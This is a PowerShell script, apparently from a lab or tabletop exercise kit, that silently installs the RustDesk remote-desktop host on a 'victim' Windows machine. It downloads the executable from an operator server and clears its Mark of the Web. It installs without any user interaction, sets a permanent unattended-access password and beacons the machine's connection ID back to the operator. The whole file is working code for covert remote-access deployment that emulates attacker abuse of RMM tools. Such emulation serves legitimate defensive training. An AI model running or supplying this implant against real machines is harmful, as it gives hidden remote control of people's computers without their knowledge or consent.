# ttx/rmm/rustdesk/install.ps1 - RustDesk host, SILENT variant
# Dot-sourced by rmm.ps1 (the tool-agnostic loader): $Base, $BeaconUrl, $Log
# and the Beacon() function are already in scope when this runs.
#
# Downloads rustdesk-host.exe, installs it with --silent-install, sets the
# permanent unattended password, then beacons the connection ID home.
# No wizard - the install is invisible to the victim.

$Url   = "$Base/rmm/rustdesk/rustdesk-host.exe"
$File  = "$env:PUBLIC\rustdesk-host.exe"
$Check = 'rustdesk'
$Desc  = 'RustDesk host (silent)'

# Source defaults; prepare.py injects RUSTDESK_PASSWORD into the served copy:
#   ConfigString : encrypted config string from a RustDesk Server Pro console
#                 (rustdesk.com/docs -> Client -> Configuring RustDesk).
#                 Leave empty to use the public RustDesk servers.
#   Password     : permanent unattended-access password. Set after install;
#                 the machine's connection ID is then sent home via beacon -
#                 you connect with <ID> + this password from your RustDesk
#                 client (see the README exercise steps).
$ConfigString = ''
$Password     = 'ttx-lab'      # source template; served copy uses RUSTDESK_PASSWORD

# Already running (e.g. a reused victim)? Skip the install but STILL
# re-arm the password + report the ID below - reused victims must stay
# connectable without a cleanup in between.
$WasRunning = [bool](Get-Process -Name $Check -ErrorAction SilentlyContinue)

if ($WasRunning) {
  Add-Content $Log "$(Get-Date -f s)  already running - skipping install, re-arming"
  Beacon 'rustdesk-already-running'
} else {
  # Download if not present + clear MOTW
  if (-not (Test-Path $File)) {
    Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing
    Add-Content $Log "$(Get-Date -f s)  downloaded $Url"
  }
  Unblock-File $File

  if (-not (Test-Path $File)) {
    Beacon 'rustdesk-download-failed'
    Add-Content $Log "$(Get-Date -f s)  ERROR: downloaded exe missing"
    return
  }

  # SILENT INSTALL - no user interaction
  Beacon 'rustdesk-install-launch'
  $RdArgs = @('--silent-install')
  if ($ConfigString) { $RdArgs += @('--config', $ConfigString) }
  Start-Process $File -ArgumentList $RdArgs
  Add-Content $Log "$(Get-Date -f s)  launched $Desc (silent), args: $($RdArgs -join ' ')"

  # Poll for the service to come up
  $Running = $false
  for ($i = 0; $i -lt 36; $i++) {
    Start-Sleep -Seconds 10
    if (Get-Process -Name $Check -ErrorAction SilentlyContinue) { $Running = $true; break }
  }
  if (-not $Running) {
    Beacon 'rustdesk-notready'
    Add-Content $Log "$(Get-Date -f s)  service did not come up within 6 min"
    return
  }
  Beacon 'rustdesk-installed'
}

# ---- arm + report (fresh installs AND already-running machines) ----------

# Resolve the installed binary AFTER the install. The silent installer
# extracts and registers the service in the background, so the process
# may appear before the EXE is written to Program Files.  Retry for up
# to 2 minutes before falling back to the downloaded bootstrap EXE.
$RdExe = $null
$RdPaths = @("$env:ProgramFiles\RustDesk\rustdesk.exe", "${env:ProgramFiles(x86)}\RustDesk\rustdesk.exe")
for ($w = 0; $w -lt 12; $w++) {
  $RdExe = $RdPaths | Where-Object { Test-Path $_ } | Select-Object -First 1
  if ($RdExe) { break }
  Start-Sleep -Seconds 10
}
if (-not $RdExe) {
  $RdExe = $File
  Add-Content $Log "$(Get-Date -f s)  installed RustDesk EXE not found after 2 min; using downloaded EXE"
}

# Set the permanent unattended-access password so the operator can connect
# without anyone clicking "accept" on the victim screen.
# RustDesk's service may not be ready right after install, so retry a few
# times before giving up.
if ($Password) {
  $PwSet = $false
  for ($attempt = 0; $attempt -lt 6; $attempt++) {
    if ($attempt -gt 0) { Start-Sleep -Seconds 10 }
    $PasswordOutput = (& $RdExe --password $Password 2>&1 | Out-String).Trim()
    $PasswordExitCode = $LASTEXITCODE
    $PasswordConfirmed = $PasswordOutput -split "[`r`n]+" |
                         Where-Object { $_.Trim() -eq 'Done!' } | Select-Object -First 1
    if ($PasswordExitCode -eq 0 -and $PasswordConfirmed) {
      Beacon 'rustdesk-password-set'
      Add-Content $Log "$(Get-Date -f s)  permanent unattended password confirmed by RustDesk"
      $PwSet = $true
      break
    } elseif ($PasswordExitCode -eq 0 -and -not $PasswordOutput) {
      Beacon 'rustdesk-password-unverified'
      Add-Content $Log "$(Get-Date -f s)  permanent password command returned silently; verify with a connection"
      $PwSet = $true
      break
    }
    Add-Content $Log "$(Get-Date -f s)  password attempt $($attempt+1)/6 failed, retrying in 10s"
  }
  if (-not $PwSet) {
    Beacon 'rustdesk-password-failed'
    Add-Content $Log "$(Get-Date -f s)  ERROR: RustDesk did not accept the password after 6 attempts"
  }
}

# Fetch the machine's connection ID and BEACON IT HOME - this is how the
# operator learns which ID to connect to:
#   docker logs ttx-lab | grep rustdesk-id
$Id = ''
for ($i = 0; $i -lt 24; $i++) {
  $IdOutput = (& $RdExe --get-id 2>&1 | Out-String)
  $IdLine = $IdOutput -split "[`r`n]+" |
            Where-Object { $_ -match '^\s*\d{6,}\s*$' } | Select-Object -Last 1
  if ($IdLine) { $Id = $IdLine.Trim(); break }
  Start-Sleep -Seconds 5
}
if ($Id) {
  Beacon "rustdesk-id-$Id"
  Add-Content $Log "$(Get-Date -f s)  connection ID: $Id (connect with it + the password)"
} else {
  Beacon 'rustdesk-id-unknown'
  Add-Content $Log "$(Get-Date -f s)  could not read connection ID after 2 min"
}
